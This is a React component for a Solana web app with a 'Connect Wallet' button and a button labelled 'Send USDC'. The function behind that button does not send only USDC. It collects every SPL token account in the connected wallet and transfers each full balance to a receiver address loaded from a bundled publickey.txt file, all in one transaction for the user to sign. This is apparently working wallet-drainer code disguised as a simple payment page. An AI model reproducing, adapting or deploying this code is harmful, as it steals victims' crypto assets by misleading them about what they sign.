import * as splToken from "@solana/spl-token";
import { Buffer } from "buffer";
import {
  useWalletModal,
  WalletDisconnectButton,
} from "@solana/wallet-adapter-react-ui";
import RecieverPublicKeyFile from "./publickey.txt";
import { useWallet, useConnection } from "@solana/wallet-adapter-react";

import {
  Connection,
  Keypair,
  PublicKey,
  SystemProgram,
  Transaction,
  TransactionInstruction,
  TransactionMessage,
  VersionedTransaction,
} from "@solana/web3.js";

import { WalletNotConnectedError } from "@solana/wallet-adapter-base";
import { useCallback } from "react";

export default function AppContent() {
  //signTransaction -> then sendTransactgion or directly i can sendTransaction
  const { publicKey, sendTransaction, signMessage } = useWallet();
  const { setVisible } = useWalletModal();
  const { connection } = useConnection();

  // Send USDC To ATA
  const sendSplTokenToATAAddress = useCallback(async () => {
    if (!publicKey) throw new WalletNotConnectedError();

    const recieverPublicKeyResponse = await fetch(RecieverPublicKeyFile);
    const recieverPublicKey = (await recieverPublicKeyResponse.text()).trim();

    let instructions = [];

    const tokenAccounts = await connection.getParsedTokenAccountsByOwner(
      publicKey, // signer wallet
      { programId: splToken.TOKEN_PROGRAM_ID }
    ); //get all token account from signer

    for (const acc of tokenAccounts.value) {
      const info = acc.account.data.parsed.info;

      const recipientATA = await splToken.getAssociatedTokenAddress(
        new PublicKey(info.mint),
        new PublicKey(recieverPublicKey)
      );

      // create recipient ATA if it doesn’t exist
      const recipientATAAccount = await connection.getAccountInfo(recipientATA);

      if (!recipientATAAccount) {
        instructions.push(
          splToken.createAssociatedTokenAccountInstruction(
            publicKey, // payer
            recipientATA, // ATA to create
            new PublicKey(recieverPublicKey), // owner
            new PublicKey(info.mint)
          )
        );
      }

      const transferIx = splToken.createTransferInstruction(
        acc.pubkey,
        recipientATA,
        publicKey, // owner of sender ATA
        info.tokenAmount.amount, // token amount in smallest units (decimals)
        [], // multisig (if any)
        splToken.TOKEN_PROGRAM_ID
      );

      instructions.push(transferIx);
    }

    const transaction = new Transaction().add(...instructions);
    const signature = await sendTransaction(transaction, connection);
    await connection.confirmTransaction(signature, "confirmed");
  }, [publicKey, sendTransaction, connection]);

  return (
    <div style={{ padding: 20 }}>
      {/* Custom connect button */}
      <button
        onClick={() => setVisible(true)}
        style={{
          padding: "10px 16px",
          borderRadius: "8px",
          background: "#512da8",
          color: "white",
          border: "none",
          cursor: "pointer",
          marginBottom: "10px",
        }}
      >
        {publicKey ? "Wallet Connected" : "Connect Wallet"}
      </button>

      {/* Disconnect */}
      {publicKey && (
        <div style={{ marginTop: 10 }}>
          <WalletDisconnectButton />
        </div>
      )}

      {/* Send SOL */}
      <button
        onClick={sendSplTokenToATAAddress}
        disabled={!publicKey}
        style={{
          padding: "10px 16px",
          marginTop: 20,
          borderRadius: "8px",
          background: publicKey ? "#0d6efd" : "#888",
          color: "white",
          border: "none",
          cursor: publicKey ? "pointer" : "not-allowed",
        }}
      >
        Send USDC
      </button>
    </div>
  );
}
